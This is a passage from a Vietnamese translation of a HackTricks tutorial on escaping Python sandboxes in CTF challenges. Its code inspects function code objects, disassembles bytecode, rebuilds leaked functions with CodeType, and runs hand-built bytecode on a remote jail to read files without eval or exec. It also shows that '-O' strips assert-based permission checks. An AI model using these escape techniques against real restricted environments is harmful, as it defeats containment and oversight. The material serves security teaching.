get_flag.__code__.co_names
()

c.co_names
('a', 'b', 'f')


#co_varnames: Local names used by the bytecode (arguments first, then the local variables)
get_flag.__code__.co_varnames
('some_input', 'var1', 'var2', 'var3')

#co_cellvars: Nonlocal variables These are the local variables of a function accessed by its inner functions.
get_flag.__code__.co_cellvars
()

#co_freevars: Free variables are the local variables of an outer function which are accessed by its inner function.
get_flag.__code__.co_freevars
()

#Get bytecode
get_flag.__code__.co_code
'd\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S'
```

### <span class="translation-source-anchor" id="disassembly-a-function"></span>**Giải hợp ngữ một hàm**

```python
import dis
dis.dis(get_flag)
  2           0 LOAD_CONST               1 (1)
              3 STORE_FAST               1 (var1)

  3           6 LOAD_CONST               2 ('secretcode')
              9 STORE_FAST               2 (var2)

  4          12 LOAD_CONST               3 ('some')
             15 LOAD_CONST               4 ('array')
             18 BUILD_LIST               2
             21 STORE_FAST               3 (var3)

  5          24 LOAD_FAST                0 (some_input)
             27 LOAD_FAST                2 (var2)
             30 COMPARE_OP               2 (==)
             33 POP_JUMP_IF_FALSE       40

  6          36 LOAD_CONST               5 ('THIS-IS-THE-FLAG!')
             39 RETURN_VALUE

  8     >>   40 LOAD_CONST               6 ('Nope')
             43 RETURN_VALUE
             44 LOAD_CONST               0 (None)
             47 RETURN_VALUE
```

Lưu ý rằng **nếu bạn không thể nhập `dis` trong môi trường Python bị giới hạn** , bạn có thể lấy **mã byte** của hàm (`get_flag.func_code.co_code`) rồi **giải hợp ngữ** cục bộ. Bạn sẽ không thấy nội dung của các biến được nạp (`LOAD_CONST`), nhưng có thể đoán chúng từ (`get_flag.func_code.co_consts`), vì `LOAD_CONST` cũng cho biết độ lệch của biến đang được nạp.

```python
dis.dis('d\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S')
          0 LOAD_CONST          1 (1)
          3 STORE_FAST          1 (1)
          6 LOAD_CONST          2 (2)
          9 STORE_FAST          2 (2)
         12 LOAD_CONST          3 (3)
         15 LOAD_CONST          4 (4)
         18 BUILD_LIST          2
         21 STORE_FAST          3 (3)
         24 LOAD_FAST           0 (0)
         27 LOAD_FAST           2 (2)
         30 COMPARE_OP          2 (==)
         33 POP_JUMP_IF_FALSE    40
         36 LOAD_CONST          5 (5)
         39 RETURN_VALUE
    >>   40 LOAD_CONST          6 (6)
         43 RETURN_VALUE
         44 LOAD_CONST          0 (0)
         47 RETURN_VALUE
```

## <span class="translation-source-anchor" id="compiling-python"></span>Biên dịch Python

Bây giờ, hãy tưởng tượng rằng bằng cách nào đó bạn có thể **trích xuất thông tin về một hàm mà bạn không thể thực thi** nhưng lại **cần** **thực thi** nó.\
Như trong ví dụ sau, bạn **có thể truy cập đối tượng mã** của hàm đó, nhưng chỉ đọc bản giải hợp ngữ thì **bạn không biết cách tính flag** (_hãy tưởng tượng một hàm `calc_flag` phức tạp hơn_).<sup>[[3]](#references)</sup>

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    def calc_flag(flag_rot2):
        return ''.join(chr(ord(c)-2) for c in flag_rot2)
    if some_input == var2:
        return calc_flag("VjkuKuVjgHnci")
    else:
        return "Nope"
```

### <span class="translation-source-anchor" id="creating-the-code-object"></span>Tạo đối tượng mã

Trước hết, chúng ta cần biết **cách tạo và thực thi một đối tượng mã** để có thể tạo một đối tượng nhằm thực thi hàm bị rò rỉ của mình:

```python
code_type = type((lambda: None).__code__)
# Check the following hint if you get an error in calling this
code_obj = code_type(co_argcount, co_kwonlyargcount,
               co_nlocals, co_stacksize, co_flags,
               co_code, co_consts, co_names,
               co_varnames, co_filename, co_name,
               co_firstlineno, co_lnotab, freevars=None,
               cellvars=None)

# Execution
eval(code_obj) #Execute as a whole script

# If you have the code of a function, execute it
mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

> [!TIP]
> Tùy thuộc vào phiên bản Python, **các tham số** của `code_type` có thể có **thứ tự khác nhau**. Cách tốt nhất để biết thứ tự các tham số trong phiên bản Python bạn đang chạy là chạy:
>
> ```
> import types
> types.CodeType.__doc__
> 'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n      flags, codestring, constants, names, varnames, filename, name,\n      firstlineno, lnotab[, freevars[, cellvars]])\n\nCreate a code object.  Not for the faint of heart.'
> ```

### <span class="translation-source-anchor" id="recreating-a-leaked-function"></span>Tái tạo hàm bị rò rỉ

> [!WARNING]
> Trong ví dụ sau, chúng ta sẽ lấy trực tiếp từ đối tượng mã của hàm tất cả dữ liệu cần thiết để tái tạo hàm. Trong một **ví dụ thực tế**, tất cả **giá trị** để thực thi hàm **`code_type`** là những gì **bạn cần làm rò rỉ**.

```python
fc = get_flag.__code__
# In a real situation the values like fc.co_argcount are the ones you need to leak
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### <span class="translation-source-anchor" id="bypass-defenses"></span>Vượt qua các biện pháp phòng thủ

Trong các ví dụ trước ở phần đầu bài viết này, bạn có thể thấy **cách thực thi bất kỳ mã Python nào bằng hàm `compile`**. Điều này thú vị vì bạn có thể **thực thi toàn bộ tập lệnh** với vòng lặp và mọi thứ chỉ trong **một dòng** (và chúng ta cũng có thể làm tương tự bằng **`exec`**).\
Dù sao thì, đôi khi việc **tạo** một **đối tượng đã biên dịch** trên máy cục bộ rồi thực thi nó trên **máy CTF** cũng hữu ích (ví dụ: vì chúng ta không có hàm `compiled` trong CTF).

Ví dụ, hãy biên dịch rồi thực thi thủ công một hàm đọc _./poc.py_:

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

Nếu bạn không thể truy cập `eval` hoặc `exec`, bạn có thể tạo một **hàm phù hợp**, nhưng gọi trực tiếp hàm đó thường sẽ thất bại với thông báo: _bộ dựng không thể truy cập trong chế độ hạn chế_. Vì vậy, bạn cần một **hàm nằm ngoài môi trường hạn chế để gọi hàm này.**

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## <span class="translation-source-anchor" id="decompiling-compiled-python"></span>Giải dịch mã Python đã biên dịch

Bằng các công cụ như [**https://www.decompiler.com/**](https://www.decompiler.com), người ta có thể **giải dịch mã** mã Python đã biên dịch.

**Xem hướng dẫn này**:


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## <span class="translation-source-anchor" id="misc-python"></span>Python linh tinh

### <span class="translation-source-anchor" id="assert"></span>Khẳng định

Python được thực thi với các tối ưu hóa bằng tham số `-O` sẽ loại bỏ các câu lệnh assert và mọi mã phụ thuộc vào giá trị của **debug**.\
Do đó, các kiểm tra như sau:<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

sẽ bị vượt qua

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Pyjail](https://lbarman.ch/blog/pyjail/)
- [2] [Thoát khỏi Python Sandbox - CTF Wiki](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [Thoát khỏi sandbox Python (bài viết lời giải vòng loại NdH 2013)](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [Thoát khỏi 'sandbox' Python](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [Eval thực sự nguy hiểm](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [Các câu lệnh Assertion có thể khiến bạn bị hack như thế nào](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733 (Thực thi mã từ xa khi đánh giá biểu thức ReportLab rl_safe_eval) – NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [PoC và bài viết phân tích CVE-2023-33733 của c53elyas](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) – Khai thác xhtml2pdf/ReportLab CVE-2023-33733 để đạt được RCE](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter – RCE qua Mirth Connect XStream, bẻ khóa hash Mirth và leo thang đặc quyền bằng đánh giá f-string của Flask](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 Quals: Bài viết lời giải của tác giả (tiếng Anh)](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [Phân tích RCE trong LLM - Blog Nghiên cứu Mối đe dọa CyberArk](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [BuckeyeCTF 2024: Bài viết lời giải của tác giả](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks – Lỗ hổng trong str.format() của Python](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom – Treebox GCTF 2022](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net - Tản mạn - Pickle](https://checkoway.net/musings/pickle)
- [17] [Phá vỡ Sandbox Python MCP của AWS](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 - So khớp mẫu cấu trúc: Đặc tả](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Tài liệu Python - Hàm tích hợp sẵn: `eval()` và `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
